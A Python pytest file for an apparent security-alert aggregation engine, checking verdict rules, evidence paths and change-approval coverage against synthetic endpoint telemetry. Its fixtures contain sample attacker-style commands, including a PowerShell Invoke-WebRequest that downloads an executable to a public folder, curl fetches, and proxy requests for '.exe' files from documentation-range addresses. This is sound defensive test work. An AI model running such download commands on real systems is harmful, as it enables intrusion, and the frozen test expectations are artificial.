    "IND-I4": lambda st, res, c, a: [len(i.ti_record_uids) for i in a.indicators if i.evidence_provenance == "external"] == [2],
    "IND-I1": lambda st, res, c, a: (not a.m.established and all(p.status == "not_independent" for p in a.m.pairs))
    if st.startswith("entailed") else (a.m.rule == "two_independent_contributing"
                                       and any(p.rule == "I-1" and p.status == "independent" for p in a.m.pairs)),
    "IND-M7": lambda st, res, c, a: any(p.rule == "I-5" and p.status == "independent" for p in a.m.pairs),
    "TI-U3": lambda st, res, c, a: a.of_kind("TI-unverified") and not any(x.startswith("TI-unverified") for x in a.m.constituents),
    "TI-R4": lambda st, res, c, a: kinds(a) == ["TI-U"] and not a.m.established,
    "TI-R6": lambda st, res, c, a: a.of_kind("S2") and a.m.rule == "unexplained_S",
    "TI-U1": lambda st, res, c, a: not a.of_kind("S2")[0].explained and a.verdict_rule == "V1",
    "TI-VL": lambda st, res, c, a: a.benign_route == "V3a" and a.indicators[0].explanation == ["c:vl:vendor_list_mitigates"],
    "CTX-SIG": lambda st, res, c, a: a.indicators[0].explained and any("vendor_list_mitigates" in e for e in a.indicators[0].explanation)
    and not Scenario(res and ROWS["8d"]().events, []).run()[2].indicators[0].explained,     # without the signature source: none
    "P1": lambda st, res, c, a: {"P1 only": kinds(a) == ["P1"], "P1-spray only": kinds(a) == ["P1-spray"],
                                 "below threshold": kinds(a) == ["U-bruteforce"] and not a.m.established}[st],
    "P1S": lambda st, res, c, a: a.of_kind("P1S") and a.m.rule == "unexplained_M_pattern",
    "P4": lambda st, res, c, a: bool(a.of_kind("P4")) is st.startswith("qualifying"),
    "S1": lambda st, res, c, a: a.m.rule == "unexplained_S" and _bases_by_statement(st, a) is None,
    "CTX-EXPL": lambda st, res, c, a: a.benign_route == "V3a" and all(i.explained for i in a.indicators if i.subsumed_by is None),
    "CTX-CONF": lambda st, res, c, a: {
        "conflicting needs linked, independently supported harmful activity": a.verdict_rule == "V2" and a.m.case3_linked
        and a.m.v2_rejected_candidate is None and (a.m.rule == "unexplained_S" or any(p.independent for p in a.m.pairs)),
        "unlinked activity is malicious, not conflicting": a.verdict_rule == "V1" and not a.m.case3_linked,
        "RF without M next to a FULL approval": not a.m.established and bool(a.uncovered_rf()),
        "uncorroborated U next to a FULL approval": not a.m.established and [i.case3_linked_to for i in _live(a)] == [[]]}[st],
    "CTX-PART": lambda st, res, c, a: any(cv.result == "PARTIAL" for cv in c.coverage) and (
        a.m.established if st == "PARTIAL does not soften M" else not any(i.explained for i in a.indicators)),
    "CTX-CM": lambda st, res, c, a: a.context_defects == ["c:chg"] if st.startswith("name-only") else a.benign_route is None,
    "CTX-DEF": lambda st, res, c, a: a.m.established and a.verdict == "malicious",
    "PROV-ATTR": lambda st, res, c, a: bool(res.unattributed_proxy) and (a.m.established is st.startswith("with M")),
    # COMP-* / TRI-*: compromise and triage are COMP-1.5 / TRIAGE-2.4; asserted only through the AGG facts they consume
    "COMP-R5": lambda st, res, c, a: not a.m.established,
    # F1/F2: the AGG part of a COMP rule is the M path COMP reads from m.paths; the compromise level and the download linkage
    # themselves are COMP-1.5's (for 15d see the revision-4.6 tests test_row_15d_rev4_6_*). "An unrelated download": since
    # revision 4.6 (OC-1) NO path has a root on the download process z - the download carries no M constituent.
    "COMP-EXEC": lambda st, res, c, a: a.m.established and bool(_sp_pair_paths(a)),
    "COMP-DL": lambda st, res, c, a: a.m.established and ((any(
        p.rule == "two_independent_contributing" and not any("{z}" in r for r in p.roots) for p in a.m.paths)
        and not any("{z}" in r for p in a.m.paths for r in p.roots))
        if st.startswith("an unrelated") else any(
        p.independence and p.independence.rule == "I-2" and any("{d}" in r for r in p.roots) for p in a.m.paths)),
    "COMP-PREC": lambda st, res, c, a: a.m.established and bool(_single_paths(a, "S1")) and any(
        p.independence and p.independence.rule == "I-2" and sorted(p.constituent_kinds) == ["TI-U", "U"] for p in a.m.paths),
    "TRI-P3": lambda st, res, c, a: a.of_kind("P3") and not a.m.established,
    "TRI-R3": lambda st, res, c, a: a.of_kind("P2") and not a.m.established,
    "TRI-U": lambda st, res, c, a: _single_u(res, c, a) is None and not a.visibility_limitations,
    "TRI-VIS": lambda st, res, c, a: _single_u(res, c, a) is None and bool(a.visibility_limitations),
    "V3b": lambda st, res, c, a: (a.benign_route == "V3b") is st.startswith("complete"),
}


def test_every_matrix_rule_has_a_checker():
    assert {r for r, *_ in MATRIX} == set(RULE_FACTS) and len(RULE_FACTS) == 35


@pytest.mark.parametrize("rule,statement,case,verdict", _matrix_rows_resolved())
def test_every_consistency_matrix_row_has_its_rule_facts(rule, statement, case, verdict):
    """§5.12 rule statements -> AGG facts (the verdict itself is asserted by the frozen-verdict test above)."""
    if case.startswith("T:"):
        res, c, a = ROWS[case[2:]]().run()
    else:
        _s, res, c, a = _draft(int(case[1:]) - 1)
    assert RULE_FACTS[rule](statement, res, c, a), (rule, statement, case, a.m, kinds(a))


# =========================================================================== acceptance-review pass F1-F4 (owner-approved 2026-12-15)
LEGACY_M = {   # pre-pass AGG (sha256 6f0582cd...): verdict rule, established, rule, constituents
    "draft D1": ("V1", True, "unexplained_M_pattern", ["P1:148de164f3b9"]), "draft D2": ("V3", False, None, []),
    "draft D3": ("V4", False, None, []), "draft D4": ("V4", False, None, []), "draft D5": ("V4", False, None, []),
    "row 10": ("V4", False, None, []), "row 11a": ("V3", False, None, []), "row 11b": ("V4", False, None, []),
    "row 12a": ("V4", False, None, []), "row 12b": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]),
    "row 13a": ("V4", False, None, []),
    "row 13b": ("V1", True, "two_independent_contributing", ["P3:241160bdcb3d", "TI-U:36fc2845cae5"]),
    "row 14a": ("V1", True, "unexplained_M_pattern", ["P4:b17a870eea90"]), "row 14b": ("V4", False, None, []),
    "row 14c": ("V3", False, None, []), "row 14d": ("V4", False, None, []),
    "row 15a": ("V1", True, "two_independent_contributing", ["TI-U:0f95564d706c", "U:8b85ae7d001e"]),
    "row 15b": ("V1", True, "two_independent_contributing", ["TI-U:0f95564d706c", "U:8b85ae7d001e"]),
    "row 15c": ("V1", True, "two_independent_contributing", ["TI-U:0f95564d706c", "U:8b85ae7d001e"]),
    # row 15d: recorded on the revision-4.5 fixture; the revision-4.6 fixture (FULL-approved download) gives the same witness
    "row 15d": ("V1", True, "two_independent_contributing", ["U:0276c9175c00", "U:357ddea060a3"]),
    "row 15e": ("V1", True, "unexplained_S", ["S1:2b9ca177abad"]),
    "row 1a": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]), "row 1b": ("V3", False, None, []),
    "row 1c": ("V2", True, "unexplained_S", ["S1:6a81c99f2ef3"]), "row 1d": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]),
    "row 1e": ("V1", True, "unexplained_S", ["S1:f07b511a818b"]), "row 1f": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]),
    "row 1g": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]), "row 1h": ("V1", True, "unexplained_S", ["S1:0c6713bff470"]),
    "row 2a": ("V1", True, "unexplained_M_pattern", ["P1:5889dcd692dd"]),
    "row 2b": ("V1", True, "unexplained_M_pattern", ["P1-spray:63e20a84296c"]), "row 2c": ("V4", False, None, []),
    "row 3a": ("V1", True, "unexplained_M_pattern", ["P1:5889dcd692dd"]),
    "row 3b": ("V1", True, "unexplained_M_pattern", ["P1:5889dcd692dd"]),
    "row 3c": ("V1", True, "unexplained_M_pattern", ["P1:5889dcd692dd"]), "row 4a": ("V4", False, None, []),
    "row 4b": ("V4", False, None, []),
    "row 4c": ("V1", True, "two_independent_contributing", ["U:8d1450eec5df", "U:f1e3aba05a0a"]),
    "row 6a": ("V3", False, None, []), "row 6b": ("V4", False, None, []), "row 6c": ("V4", False, None, []),
    "row 6d": ("V4", False, None, []), "row 7a": ("V4", False, None, []),
    "row 7b": ("V2", True, "contributing_plus_rf", ["U:001b0026d98c", "RF5:file_write:f1545c815ffd1f25"]),
    "row 7c": ("V1", True, "contributing_plus_rf", ["U:001b0026d98c", "RF5:file_write:4de06ac1ed2ab7da"]),
    "row 8a": ("V1", True, "unexplained_S", ["S2:12d93a288163"]), "row 8b": ("V1", True, "unexplained_S", ["S2:f6cf2999f391"]),
    "row 8c": ("V4", False, None, []), "row 8d": ("V3", False, None, []), "row 8e": ("V4", False, None, []),
    "row 8f": ("V4", False, None, []), "row 8g": ("V4", False, None, []), "row 8h": ("V4", False, None, []),
    "row 9a": ("V4", False, None, []), "row 9b": ("V4", False, None, []),
    "row 9c": ("V1", True, "two_independent_contributing", ["P2:46e4a28410a7", "TI-U:d8a48cdd8a15"]),
    "row 9d": ("V1", True, "unexplained_S", ["S2:d8a48cdd8a15"]), "row 9e": ("V1", True, "unexplained_S", ["S2:85dcabdce807"]),
    "row 9f": ("V4", False, None, []),
    "row 9g": ("V1", True, "two_independent_contributing", ["P2:46e4a28410a7", "TI-U:d8a48cdd8a15"]),
    "row 9h": ("V1", True, "unexplained_S", ["S1:e22fe570dda2"]), "row 9i": ("V3", False, None, []),
    "row 9j": ("V4", False, None, []), "row 9k": ("V4", False, None, []), "row 9l": ("V4", False, None, []),
    "row 9m": ("V1", True, "two_independent_contributing", ["P2:a43f41d0efd2", "TI-U:d8a48cdd8a15"]),
}


def _paths(a):
    return [(p.evaluation_pass, p.rule, p.constituent_kinds, p.independence.rule if p.independence else None) for p in a.m.paths]


def test_f1_legacy_m_fields_unchanged_and_paths_consistent_on_every_frozen_case():
    """F1: verdict rule, M state, m.rule and the legacy m.constituents equal the PRE-PASS implementation on all 61 rows and D1-D5
    (LEGACY_M was computed by the pre-pass agg.py, sha256 6f0582cd..., in the r5 clean clone). m.paths: paths[0] is the legacy
    witness; every path is a live, unexplained combination of the pass that established M; a V1 result lists only case-3-free
    V1-pass paths, a V2 result only case-3 V2-pass paths; every pair path's decision is AGG's own decision in m.pairs."""
    cases = _all_frozen_cases()
    assert len(cases) == len(LEGACY_M) == 66
    for name, res, c, a in cases:
        assert (a.verdict_rule, a.m.established, a.m.rule, a.m.constituents) == LEGACY_M[name], name
        if not a.m.established:
            assert a.m.paths == [], name
            continue
        p0 = a.m.paths[0]
        assert (p0.rule, p0.constituents) == (a.m.rule, a.m.constituents), name
        assert {p.evaluation_pass for p in a.m.paths} == {a.verdict_rule}, name
        assert all(bool(p.case3_linked_to) is (a.verdict_rule == "V2") for p in a.m.paths), name
        assert len({p.path_id for p in a.m.paths}) == len(a.m.paths), name
        # completeness: every live S / M-pattern of the deciding pass is its own path; every independent pair is a path
        singles = {p.constituents[0] for p in a.m.paths if p.rule in ("unexplained_S", "unexplained_M_pattern")}
        if a.verdict_rule == "V1":
            assert singles == {i.indicator_id for i in _live(a) if i.tier in ("S", "M_pattern") and not i.case3_linked_to}, name
        assert {(p.independence.a, p.independence.b) for p in a.m.paths if p.independence} == {
            (d.a, d.b) for d in a.m.pairs if d.status == "independent"}, name
        rfs = {r.rf_id: r for r in a.red_flags}
        for p in a.m.paths:
            for cid in p.constituents:
                if cid in rfs:
                    assert not rfs[cid].covered and rfs[cid].counts_for_m and p.constituent_roots[cid] == [rfs[cid].root], (name, cid)
                else:
                    i = a.indicator(cid)
                    assert not i.explained and i.subsumed_by is None and p.constituent_roots[cid] == i.roots, (name, cid)
            if p.independence:
                assert p.independence in a.m.pairs and p.independence.status == "independent", (name, p.path_id)


def test_f1_row_9h_exposes_its_s1_path_and_its_independent_p2_ti_u_path():
    """F1 / row 9h: the legacy witness is S1 alone (on the follow-on process y); m.paths adds the download-linked P2 + TI-U pair,
    decided INDEPENDENT by AGG under I-2 - COMP reads it, it never re-evaluates independence."""
    res, c, a = ROWS["9h"]().run()
    assert (a.verdict_rule, a.m.rule, a.m.constituents) == ("V1", "unexplained_S", LEGACY_M["row 9h"][3])
    assert _paths(a) == [("V1", "unexplained_S", ["S1"], None), ("V1", "two_independent_contributing", ["P2", "TI-U"], "I-2")]
    s1, pair = a.m.paths
    assert a.indicator(s1.constituents[0]).roots == ["PI:guid|adm05|{y}"] and s1.constituents == a.m.constituents
    p2, tiu = (a.indicator(x) for x in pair.constituents)
    d = pair.independence
    assert (d.a, d.b, d.status, d.independent) == (p2.indicator_id, tiu.indicator_id, "independent", True)
    assert pair.constituent_roots == {p2.indicator_id: ["PI:guid|adm05|{p}"], tiu.indicator_id: []}
    assert pair.roots == ["PI:guid|adm05|{p}"] and tiu.observables == ["OBS:198.51.100.23"]
    assert not p2.explained and not tiu.explained and pair.case3_linked_to == []


def test_f1_row_15e_exposes_its_s1_path_and_its_independent_u_ti_u_path():
    """F1 / row 15e: S1 (Sysmon 10 access only, basis b) is the legacy witness; m.paths adds the download-linked U + TI-U pair."""
    res, c, a = ROWS["15e"]().run()
    assert (a.verdict_rule, a.m.rule, a.m.constituents) == ("V1", "unexplained_S", LEGACY_M["row 15e"][3])
    assert _paths(a) == [("V1", "unexplained_S", ["S1"], None), ("V1", "two_independent_contributing", ["TI-U", "U"], "I-2")]
    s1, pair = a.m.paths
    assert a.indicator(s1.constituents[0]).s1_bases == ["b"]
    tiu, u = (a.indicator(x) for x in pair.constituents)
    assert (pair.independence.a, pair.independence.b, pair.independence.status) == (tiu.indicator_id, u.indicator_id, "independent")
    assert u.roots == ["PI:guid|adm05|{d}"] and pair.roots == ["PI:guid|adm05|{d}"] and tiu.observables == ["OBS:198.51.100.70"]


def test_f1_enumeration_is_exhaustive_and_deterministic():
    """F1: three mutually independent U on three unrelated processes -> all three pairs are paths (not only the first); the
    output is identical for permuted input."""
    evs = [proc("ux", pid=5000, parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")),
           proc("uw", pid=5100, parent=EXPLORER, user="CORP\\carol", cmd=enc("Get-Service")), follow_on("uy")]
    props = [G("ux", labels=["obfuscated_command"]), G("uw", labels=["obfuscated_command"]), G("uy", labels=["local_account_creation"])]
    a = run(evs, props)[2]
    ids = sorted(i.indicator_id for i in _live(a))
    assert len(ids) == 3 and a.m.rule == "two_independent_contributing"
    assert [tuple(p.constituents) for p in a.m.paths] == list(combinations(ids, 2))
    assert all(p.independence.status == "independent" and p.independence.rule == "I-1" for p in a.m.paths)
    assert len(a.m.pairs) == 3 and (a.m.rule, a.m.constituents) == (a.m.paths[0].rule, a.m.paths[0].constituents)
    b = run(list(reversed(evs)), list(reversed(props)))[2]
    assert [p.model_dump() for p in b.m.paths] == [p.model_dump() for p in a.m.paths]
    a15c = ROWS["15c"]().run()[2]                     # a frozen row with several independent pairs and U + RF paths
    assert [p.rule for p in a15c.m.paths].count("two_independent_contributing") == 3 and len(a15c.m.paths) == 5


# ---------------------------------------------------------------------------- revision 4.6: row 15d (OC-1 resolved by R-a)
# OC-1 (closed 2026-12-15): the revision-4.5 row-15d fixture realised "the download carries no M constituent" with a plain,
# unapproved download whose uncovered RF1/RF4/RF5 gave six valid U + RF paths on its root. The owner kept the literal §5.8(a)
# rule and those paths, and revised only the row's premise (revision 4.6): the download is FULL-approved. AGG facts only here;
# compromise and triage are COMP-1.5 / TRIAGE-2.4 (not implemented).
U_PAIR_15D = "two_independent_contributing:U:0276c9175c00+U:357ddea060a3"
Z_KEY, ZE_KEY = "guid|adm05|{z}", "guid|adm05|{ze}"


def test_row_15d_rev4_6_has_exactly_one_independent_u_plus_u_path():
    res, c, a = ROWS["15d"]().run()
    assert (a.verdict, a.verdict_rule, a.m.established, a.m.case3_linked) == ("malicious", "V1", True, False)
    assert [p.path_id for p in a.m.paths] == [U_PAIR_15D]
    p = a.m.paths[0]
    assert p.evaluation_pass == "V1" and p.case3_linked_to == [] and sorted(p.constituent_kinds) == ["U", "U"]
    assert (p.independence.status, p.independence.rule) == ("independent", "I-1")
    assert p.roots == ["PI:guid|adm05|{ux}", "PI:guid|adm05|{uy}"]
    assert (a.m.rule, a.m.constituents) == tuple(LEGACY_M["row 15d"][2:])
    assert [(d.a, d.b, d.status) for d in a.m.pairs] == [("U:0276c9175c00", "U:357ddea060a3", "independent")]
    assert a.m.v2_rejected_candidate is None
    live = _live(a)
    assert sorted(i.indicator_id for i in live) == ["U:0276c9175c00", "U:357ddea060a3"]
    assert all(not i.explained and i.case3_linked_to == [] for i in live)
    assert not any(Z_KEY in r or ZE_KEY in r for i in a.indicators for r in i.roots)      # no indicator on P-Z or the payload


def test_row_15d_rev4_6_rf1_rf4_rf5_exist_are_covered_and_never_enter_m():
    """Four separate facts: the records exist; counts_for_m (I-3 allocation only) is true; all are covered; none is pair-eligible
    (pair eligibility needs uncovered AND counts_for_m), so no uncovered, M-establishing constituent remains on P-Z's root."""
    res, c, a = ROWS["15d"]().run()
    rfs = {r.rf: r for r in a.red_flags}
    assert len(a.red_flags) == 3 and sorted(rfs) == ["RF1", "RF4", "RF5"]                  # the records EXIST
    assert all(r.root == "PI:" + Z_KEY and r.process_key == Z_KEY for r in rfs.values())
    assert all(r.counts_for_m for r in rfs.values())                                       # I-3: nothing competes for the dest
    assert all(r.covered and r.case3_linked_to == [] and r.suppressed_by is None for r in rfs.values())
    assert rfs["RF1"].coverage == ["part of the exact approved command"] and rfs["RF1"].record_uids == ["c:z"]
    assert rfs["RF4"].coverage == ["c:chg:entailed_by_approved_content", "c:chg:listed_in_approved_destinations"]
    assert rfs["RF4"].record_uids == ["c:zn", "c:zpx"]
    assert rfs["RF5"].coverage == ["c:chg:entailed_by_approved_content", "c:chg:listed_in_approved_paths"]
    assert rfs["RF5"].record_uids == ["c:zw"]
    pair_eligible = [r for r in a.red_flags if not r.covered and r.counts_for_m]
    assert pair_eligible == [] and a.uncovered_rf() == []
    rf_ids = {r.rf_id for r in a.red_flags}
    assert not rf_ids & {x for p in a.m.paths for x in p.constituents}
    assert not any(d.a in rf_ids or d.b in rf_ids for d in a.m.pairs)                     # never even evaluated as a pair
    assert not any(Z_KEY in r for p in a.m.paths for r in p.roots)
    assert a.uncovered_rf_roots() == [] and a.visibility_limitations == [] and a.context_defects == []


def test_row_15d_rev4_6_script_hash_links_the_approval_and_is_not_a_payload_hash():
    s = ROWS["15d"]()
    res, c, a = s.run()
    by_uid = {e.event_uid: e for e in s.events}
    decoded = base64.b64decode(by_uid["c:z"].command_line.split("-EncodedCommand ")[1]).decode("utf-16-le")
    script_hash = hashlib.sha256(decoded.encode("utf-8")).hexdigest()
    assert decoded == ZDL_SCRIPT and script_hash == sha(ZDL_SCRIPT)
    assert by_uid["c:chg"].metadata["approved_actions"][0]["content_sha256_derived"] == script_hash
    assert by_uid["c:att"].metadata["script_text_sha256_derived"] == script_hash
    assert by_uid["c:chg"].metadata["approved_actions"][0]["approved_content_ref"] == by_uid["c:att"].metadata["attachment_id"]
    assert "configmgr_script_name" not in by_uid["c:chg"].metadata["approved_actions"][0]
    cz = [cv for cv in c.coverage if cv.process_key == Z_KEY]
    assert len(cz) == 1 and (cz[0].result, cz[0].effect, cz[0].linked_action) == ("FULL", "legitimate_authorisation", 0)
    assert set(cz[0].dimensions.values()) == {"match"} and len(cz[0].dimensions) == 8
    assert cz[0].reasons == ["action[0]: executed-content hash equals the approved export hash"]
    # the PAYLOAD (tool.exe) has no hash: no content-hash record, no file_hash behaviour instance, no TI, nothing tied
    assert not any(e.event_id == 29 or e.category in ("file_executable", "edr_file") for e in s.events)
    assert not [b for b in res.behaviour_instances if b.kind == "file_hash"]
    assert c.ti == [] and c.ti_by_observable == {} and not any(i.known_malicious_content or i.ti_record_uids for i in a.indicators)
    payload_records = [e for e in s.events if e.event_uid in ("c:zw", "c:ze")]
    assert all(script_hash not in json.dumps(e.model_dump(mode="json")) for e in payload_records)


def test_row_15d_rev4_6_executed_payload_is_unrelated_and_only_a_case3_candidate():
    """Two separate facts: the change compared with the payload's own start is UNRELATED (mechanism mismatch); as a descendant
    of P-Z the start is a case-3 CANDIDATE of the approval. No indicator or red flag is on it, so no M is established on it:
    it is not harmful case-3 activity and gives no V2."""
    res, c, a = ROWS["15d"]().run()
    assert res.process_identity["c:ze"].key == ZE_KEY
    ce = [cv for cv in c.coverage if cv.process_key == ZE_KEY]
    assert len(ce) == 1
    cv = ce[0]
    assert (cv.result, cv.effect, cv.context_defect, cv.linked_action) == ("UNRELATED", "none", False, 0)
    assert cv.dimensions == {"status": "match", "host": "match", "time": "match", "mechanism": "mismatch", "principal": "match",
                             "independent_telemetry": "match", "process_identity": "match", "action": "not_observable"}
    assert [s.au_process_key for s in c.explanation_scopes] == [Z_KEY]
    scope = c.explanation_scopes[0]
    assert scope.descendant_process_keys == [ZE_KEY] and scope.case3_candidate_bi_ids == [cv.bi_id]
    assert scope.case3_attribution == {cv.bi_id: "descendant:" + ZE_KEY}
    assert cv.bi_id not in scope.explained_bi_ids and len(scope.explained_bi_ids) == 3 and not scope.rf7_on_root
    assert scope.logon_session_attribution == "not_evaluated"
    assert not [d for d in c.derived if d.process_key == ZE_KEY]
    assert not any(ZE_KEY in i.process_keys or ZE_KEY in r for i in a.indicators for r in i.roots)
    assert not any(r.process_key == ZE_KEY for r in a.red_flags)
    assert not any(i.case3_linked_to for i in a.indicators) and not any(r.case3_linked_to for r in a.red_flags)
    assert a.verdict_rule == "V1" and not a.m.case3_linked


def test_row_15d_rev4_6_label_entailment_positive_control():
    """A supported label whose observable is entailed by the decoded approved script and FULL-covered is explained (case 2):
    `ingress_tool_transfer` on P-Z's start (the exact approved script) and on its flow to the approved, listed destination."""
    s = ROWS["15d"]()
    res, c, a = s.run(proposals=s.proposals + [G("z", labels=["ingress_tool_transfer"]),
                                                G("zn", "zpx", labels=["ingress_tool_transfer"])])
    on_z = sorted((i for i in a.indicators if i.subsumed_by is None and i.roots == ["PI:" + Z_KEY]), key=lambda i: i.bi_ids)
    assert [i.bi_ids[0].split(":")[0] for i in on_z] == ["network_flow", "process_start"]
    assert all(i.kind == "U" and i.explained and i.explanation == ["c:chg:case2:" + Z_KEY] and not i.case3_linked_to for i in on_z)
    assert {b for i in on_z for b in i.bi_ids} <= set(c.explanation_scopes[0].explained_bi_ids)
    assert [p.path_id for p in a.m.paths] == [U_PAIR_15D] and a.uncovered_rf() == []


def test_row_15d_rev4_6_label_entailment_negative_control():
    """The same label on an observable the approved script does NOT entail (a flow from P-Z to a destination the script does not
    name and the approval does not list) is not explained: it is case-3 activity of P-Z, with uncovered RF4/RF6. The approval
    is not broadened, and the approved observables stay covered."""
    s = ROWS["15d"]()
    other = "198.51.100.81"
    extra = [net("zn2", t(106), "{z}", other, pid=6100, port=80), proxy("zpx2", t(106), other, f"http://{other}/x.exe", port=80)]
    res, c, a = s.run(events=s.events + extra, proposals=s.proposals + [G("zn2", "zpx2", labels=["ingress_tool_transfer"])])
    u = [i for i in a.indicators if i.group_id == "G:zn2+zpx2"]
    assert len(u) == 1 and u[0].kind == "U" and not u[0].explained and u[0].explanation == []
    assert u[0].case3_linked_to == [Z_KEY] and u[0].bi_ids[0] in c.explanation_scopes[0].case3_candidate_bi_ids
    assert u[0].bi_ids[0] not in c.explanation_scopes[0].explained_bi_ids
    new_rfs = {r.rf: r for r in a.red_flags if set(r.record_uids) & {"c:zn2", "c:zpx2"}}
    assert sorted(new_rfs) == ["RF4", "RF6"] and not any(r.covered for r in new_rfs.values())
    assert all(r.covered for r in a.red_flags if r.rf in ("RF1", "RF5") or r.record_uids == ["c:zn", "c:zpx"])


def test_row_15d_rev4_6_without_the_content_link_the_red_flags_are_uncovered():
    """Controls: the covering is the approval's. Without the attached export (DEFECTIVE) or with an executed script that differs
    from it (CONTRADICTED, RF7), RF1/RF4/RF5 are uncovered and U + RF paths appear on P-Z's root."""
    for evs, result, extra_rf in (
            (_u_pair_15d() + _approved_configmgr_download(attachment=False) + [_payload_exec_15d()], "DEFECTIVE", []),
            (_u_pair_15d() + _approved_configmgr_download(exec_script=ZDL_SCRIPT + "; Start-Process " + TOOL)
             + [_payload_exec_15d()], "CONTRADICTED", ["RF7"])):
        res, c, a = run(evs, _labels_15d())
        assert [cv.result for cv in c.coverage if cv.process_key == Z_KEY] == [result]
        assert sorted(r.rf for r in a.red_flags) == sorted(["RF1", "RF4", "RF5"] + extra_rf)
        assert not any(r.covered for r in a.red_flags) and a.uncovered_rf_roots() == ["PI:" + Z_KEY]
        on_z = [p for p in a.m.paths if any(Z_KEY in r for r in p.roots)]
        assert len(on_z) >= 6 and all(p.rule == "contributing_plus_rf" for p in on_z) and U_PAIR_15D in [p.path_id for p in a.m.paths]


def test_row_15d_unapproved_variant_keeps_its_six_valid_u_plus_rf_paths():
    """The non-frozen derived variant (revision 4.5's fixture, unchanged): the exhaustive enumeration still yields the U + U
    witness and, under §5.6 I-5, six valid U + RF paths with a constituent on the download's root. No path is filtered or
    discarded; how COMP-1.5 levels them (§5.8(a) literal) is COMP's, not asserted here."""
    assert "15d_unapproved_variant" not in ROWS and "_row_15d_unapproved_variant" not in ROWS
    a = _row_15d_unapproved_variant().run()[2]
    assert (a.verdict, a.verdict_rule) == ("malicious", "V1")
    assert (a.m.rule, a.m.constituents) == tuple(LEGACY_M["row 15d"][2:]) and a.m.paths[0].path_id == U_PAIR_15D
    assert not any(Z_KEY in r for r in a.m.paths[0].roots)
    on_z = [p for p in a.m.paths if any(Z_KEY in r for r in p.roots)]
    assert len(on_z) == 6 and len(a.m.paths) == 7
    assert sorted({p.constituent_kinds[1] for p in on_z}) == ["RF1", "RF4", "RF5"]
    assert all(p.rule == "contributing_plus_rf" and p.independence.rule == "I-5" and p.evaluation_pass == "V1" for p in on_z)
    assert all(not r.covered and r.counts_for_m and r.root == "PI:" + Z_KEY for r in a.red_flags)
    assert a.uncovered_rf_roots() == ["PI:" + Z_KEY]


def test_f1_diagnostic_candidates_never_enter_m_paths():
    """F1 / Q1 / G-2: a rejected V2 candidate is never M and never a path; MPath cannot even represent the diagnostic pass."""
    a = _d_agg_1()[2]
    assert a.m.v2_rejected_candidate is not None and not a.m.established and a.m.paths == [] and a.m.rule is None
    a = _b3()[2]
    assert a.m.v2_rejected_candidate is not None and a.m.paths == []
    pd = agg.PairDecision(a="U:a", b="U:b", status="independent", independent=True, rule="I-1", reason="r")
    ok = dict(path_id="two_independent_contributing:U:a+U:b", rule="two_independent_contributing", evaluation_pass="V1",
              constituents=["U:a", "U:b"], constituent_kinds=["U", "U"], constituent_roots={"U:a": ["PI:a"], "U:b": ["PI:b"]},
              roots=["PI:a", "PI:b"], independence=pd)
    agg.MPath(**ok)
    for bad in (dict(evaluation_pass="diagnostic"), dict(independence=None), dict(constituents=["U:a"]),
                dict(independence=pd.model_copy(update=dict(status="unresolved", independent=False))),
                dict(independence=pd.model_copy(update=dict(b="U:c"))),
                dict(rule="unexplained_S", constituents=["U:a"], constituent_kinds=["U"], constituent_roots={"U:a": []})):
        with pytest.raises(ValueError):
            agg.MPath(**{**ok, **bad})


# ---------------------------------------------------------------------------- F3: diagnostic pairs never create limitations
AU_URL = "http://198.51.100.77/inv.txt"


def _au_download(extra=(), props=(), second=False):
    """D-AGG-1's AU (approved encoded script, empty declared destination list) whose flow c:n carries an attributed proxy 2xx of
    AU_URL; optionally a second unlisted download (c:n2 / c:px2)."""
    evs = [change(approved_actions=[action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP)]),
           content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)), net("n", t(2), "{p}", "198.51.100.77"),
           proxy("px", t(2), "198.51.100.77", AU_URL)]
    if second:
        evs += [net("n2", t(4), "{p}", "198.51.100.78"), proxy("px2", t(4), "198.51.100.78", "http://198.51.100.78/b.txt")]
    return run(evs + list(extra), list(props))


def _x_naming_au_url():
    """An unrelated process (no CI-8 lineage to the AU) whose encoded command names AU_URL exactly."""
    return proc("x", pid=4400, parent=EXPLORER, user="CORP\\bob", cmd=enc(f"$u='{AU_URL}'; Get-Date"))


def _b3():
    """A case-3 descendant pb of the AU names STAGE_URL; an unrelated q downloads exactly that URL (no lineage); RF6 (the AU's
    unlisted destination) is excluded from the V2 pass."""
    pb = proc("pb", ts=t(10), pid=8800, image=PS, parent=PS, ppid=7120,
              cmd=rf"powershell.exe -Command Invoke-WebRequest -Uri {STAGE_URL} -OutFile C:\Users\Public\s.exe")
    q = proc("q", pid=4401, image=CURL, parent=EXPLORER, user="CORP\\bob", cmd="curl.exe --silent --remote-name-all")
    evs = [change(approved_actions=[action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP)]),
           content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)), net("n", t(2), "{p}", "198.51.100.77"), pb, q,
           net("qn", t(12), "{q}", STAGE_IP, pid=4401, image=CURL, port=80), proxy("qpx", t(12), STAGE_IP, STAGE_URL, port=80)]
    return run(evs, [G("pb", labels=["ingress_tool_transfer"]), G("qn", "qpx", labels=["ingress_tool_transfer"])])


def test_f3_diagnostic_only_unresolved_pair_never_creates_a_limitation():
    """F3 (A vs A'). A: x names the AU's exact URL; the pair (U_x, RF6 of that destination) is unresolved, but RF6 is case-3
    (not in V1) and defeats the AU (excluded from V2), so only the diagnostic pass evaluates it, and no candidate forms. A' adds
    an unrelated second unlisted download whose RF6' pairs independently with U_x -> a diagnostic candidate forms and keeps the
    same unresolved pair in its diagnostic pairs. In both: no unresolved V1/V2 pair, no limitation, no blocker, V4 - the
    candidate's existence changes no visibility limitation."""
    gx = G("x", labels=["obfuscated_command"])
    a = _au_download([_x_naming_au_url()], [gx])[2]
    a2 = _au_download([_x_naming_au_url()], [gx], second=True)[2]
    for r in (a, a2):
        assert not r.m.established and r.verdict == "insufficient_evidence" and r.m.paths == []
        assert not any(p.status == "unresolved" for p in r.m.pairs)
        assert "independence_unresolved" not in _lims(r) and not _blk(r, "independence unresolved")
    assert a.m.v2_rejected_candidate is None and _lims(a) == _lims(a2)
